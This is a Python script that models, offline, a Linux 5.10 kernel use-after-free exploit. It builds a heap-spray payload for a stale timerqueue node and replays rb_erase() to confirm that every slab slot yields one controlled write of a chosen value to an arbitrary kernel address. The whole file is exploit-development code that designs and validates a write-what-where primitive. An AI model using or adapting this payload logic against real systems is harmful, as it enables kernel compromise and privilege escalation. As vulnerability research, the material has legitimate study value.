#!/usr/bin/env python3
"""Offline model of the 5.10 timerqueue_del()/rb_erase() walk against our
payload, for every possible victim slot and for both 4 KiB halves of the
order-1 slab.

Kernel view: the stale node sits at slab_base + k*0x118 + 0x78 and rb_erase()
takes the "child is rb_left" arm, which performs

    T->__rb_parent_color = node->__rb_parent_color

so the *target* address lives at node+0x10 and the *written value* at node+0x00.

The payload (4096 bytes, all zero) therefore carries T at
(new node+0x10) & 0xFFF for every k.  We replay:

    if pc == node:                 -> RB_EMPTY_NODE (WARN_ON_ONCE)
    if head->rb_leftmost == node:  -> head->rb_leftmost = rb_next(node)
    rb_erase(node, head)
    node->pc = node                (RB_CLEAR_NODE)
    ((struct cpu_timer *)node)->head = NULL   (node + 0x20)

and require: exactly one write, to T, of value pc; no write outside our page and
the (dying) tree head; rb_next() terminates.
"""
NODE_OFF = 0x78
STRIDE = 0x118
OBJS = 29
PAGE = 4096
SLAB = 8192

TARGET = 0x00000000_00c0ffee00      # arbitrary 8-byte-aligned kernel address


def build(t):
    buf = bytearray(PAGE)
    for k in range(OBJS):
        node = NODE_OFF + k * STRIDE
        q = (node + 0x10) & (PAGE - 1)
        buf[q:q + 8] = t.to_bytes(8, 'little')
    return buf


class Mem:
    def __init__(self, page_base, buf):
        self.base = page_base
        self.buf = buf
        self.writes = []
        self.other = {}

    def rd(self, addr, n=8):
        if self.base <= addr and addr + n <= self.base + PAGE:
            o = addr - self.base
            return int.from_bytes(self.buf[o:o + n], 'little')
        if addr == TARGET:
            return 0
        return self.other.get(addr, 0)

    def wr(self, addr, val, what):
        if self.base <= addr and addr + 8 <= self.base + PAGE:
            o = addr - self.base
            self.buf[o:o + 8] = val.to_bytes(8, 'little')
            self.writes.append(('page', addr, val, what))
        elif addr == TARGET:
            self.writes.append(('TARGET', addr, val, what))
        else:
            self.writes.append(('foreign', addr, val, what))
            self.other[addr] = val


def rb_next(m, node):
    if m.rd(node) == node:                    # RB_EMPTY_NODE
        return None
    r = m.rd(node + 8)
    if r:
        cur = r
        while m.rd(cur + 0x10):
            cur = m.rd(cur + 0x10)
        return cur
    guard = 0
    while True:
        parent = m.rd(node) & ~3
        if not parent:
            return None
        if m.rd(parent + 8) != node:
            return parent
        node = parent
        guard += 1
        if guard > 8:
            raise SystemExit('rb_next did not terminate')


def rb_erase(m, node):
    child = m.rd(node + 8)
    tmp = m.rd(node + 0x10)
    if not tmp:
        pc = m.rd(node)
        parent = pc & ~3
        if parent:
            slot = parent + 0x10 if m.rd(parent + 0x10) == node else parent + 8
            m.wr(slot, child, 'change_child')
        else:
            m.wr(0, child, 'root_change_child')
        if child:
            m.wr(child, pc, 'child_pc')
            return False
        return bool(pc & 1) and parent != 0
    if not child:
        pc = m.rd(node)
        m.wr(tmp, pc, 'PRIMITIVE tmp->pc = pc')      # *** the write ***
        parent = pc & ~3
        if parent:
            slot = parent + 0x10 if m.rd(parent + 0x10) == node else parent + 8
            m.wr(slot, tmp, 'change_child')
        return False
    raise SystemExit('payload drove rb_erase into the two-children arm')


def one_round(k, t):
    base = (0x1000000 + SLAB - 1) & ~(SLAB - 1)
    buf = build(t)
    idx = 0 if (NODE_OFF + k * STRIDE) < PAGE else 1
    m = Mem(base + idx * PAGE, buf)
    node = base + NODE_OFF + k * STRIDE
    head = 0x500000000000
    m.other[head] = node            # rb_root.rb_node
    m.other[head + 8] = node        # rb_leftmost
    want_warn = (m.rd(node) == node)
    pc = m.rd(node)
    warn = want_warn
    if m.rd(head + 8) == node:
        nxt = rb_next(m, node)
        m.wr(head + 8, nxt or 0, 'leftmost')
    rb_erase(m, node)
    m.wr(node, node, 'clear_node')
    m.other.setdefault(node + 0x20, 0)
    hits = [w for w in m.writes if w[0] == 'TARGET']
    bad = [w for w in m.writes if w[0] == 'foreign' and w[1] != head]
    return warn, pc, hits, bad


def main():
    ok = True
    for k in range(OBJS):
        warn, pc, hits, bad = one_round(k, TARGET)
        good = (not warn and len(hits) == 1 and hits[0][2] == pc and not bad)
        ok = ok and good
        print('k=%-2d node_off=%#06x warn=%d writes=%d value=%#x foreign=%d %s'
              % (k, NODE_OFF + k * STRIDE, warn, len(hits),
                 hits[0][2] if hits else 0, len(bad), 'OK' if good else 'FAIL'))
        if bad:
            for w in bad:
                print('     foreign:', hex(w[1]), hex(w[2]), w[3])
    print('\nALL SLOTS OK' if ok else '\nFAILURES PRESENT')


if __name__ == '__main__':
    main()
